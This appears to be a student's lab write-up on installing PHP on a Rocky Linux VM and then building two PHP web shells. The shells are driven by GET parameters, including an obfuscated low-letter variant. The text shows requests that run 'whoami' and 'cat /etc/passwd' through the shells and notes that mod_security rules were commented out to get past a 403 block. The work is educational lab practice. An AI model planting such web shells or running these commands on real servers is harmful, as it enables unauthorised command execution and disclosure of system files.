Lab Prep - Install PHP

On Rocky Web VM, to obtain a list of available PHP versions:
* dnf module list php

Activate (enable) a newer module:
* dnf module enable php:8.2

Install PHP with modules usually installed with it:
* dnf install php php-cli php-gd php-curl php-zip php-mbstring

Validate installed version:
* php -v

Looks like:
<img width="604" height="129" alt="image" src="https://github.com/user-attachments/assets/114b2df4-feb6-441e-9e08-bd534ed97af6" />

Create the file /var/www/html/info.php:
* nano /var/www/html/info.php

With the following syntax:
<img width="149" height="73" alt="image" src="https://github.com/user-attachments/assets/8902d758-40b0-47d6-8722-c60717cce3e6" />

Save and exit:
* Control s
* Control x

Restart httpd:
* sudo systemctl restart httpd

On Kali -> http://10.0.17.151/info.php:
* Displays default PHP config info:
<img width="1415" height="848" alt="image" src="https://github.com/user-attachments/assets/7b65689a-8288-4b1b-9ace-63d4bd9f4c1f" />

## Challenge 1 (80 Points): Build a simple PHP Shell that allows command execution through GET request:

**/var/www/html is the default web directory for Apache in CentOS**

* nano /var/www/html/chal1.php
* Inside looks like:
<img width="865" height="151" alt="image" src="https://github.com/user-attachments/assets/731b5612-bd87-4cc1-92dc-b0191ceeb5e6" />

* Navigate to http://10.0.17.151/chal1.php?cmd=whoami
* Navigate to http://10.0.17.151/chal1.php?cmd=cat%20/etc/passwd

# Gives an 403 Forbidden - Seems to be due to mod_security

* I went back to my github to comment out everything here:
<img width="885" height="332" alt="image" src="https://github.com/user-attachments/assets/9f439068-a419-4b16-b058-014c4a46be83" />

Now **http://10.0.17.151/chal1.php?cmd=cat%20/etc/passwd** displays:
<img width="1418" height="1070" alt="image" src="https://github.com/user-attachments/assets/d44fb331-3e73-4a17-a540-a1d15e037a6a" />

Try other commands:
* <img width="1388" height="198" alt="image" src="https://github.com/user-attachments/assets/617667ce-a3ae-444c-8715-89c7711870e5" />
* <img width="1407" height="224" alt="image" src="https://github.com/user-attachments/assets/cb4ff780-23c6-45a3-bd74-5fedc6d2830a" />

## Challenge 2 (20 Points):

Build a PHP Web Shell with minimal "letters":

**/var/www/html is the default web directory for Apache in CentOS**

* nano /var/www/html/chal2.php
* Inside looks like:
<img width="882" height="99" alt="image" src="https://github.com/user-attachments/assets/f66a550f-76c1-4f65-833e-cf4fe428e997" />

* Navigating to http://10.0.17.151/chal2.php?_=system&__=cat%20/etc/passwd displays:
<img width="1418" height="1069" alt="image" src="https://github.com/user-attachments/assets/b0e10df8-efdd-46c5-b8f0-331b21dbb7d6" />
* Navigating to http://10.0.17.151/chal2.php?_=system&__=whoami displays:
<img width="1176" height="198" alt="image" src="https://github.com/user-attachments/assets/987fb5cc-ad34-4694-8886-8d56c33fb9b9" />
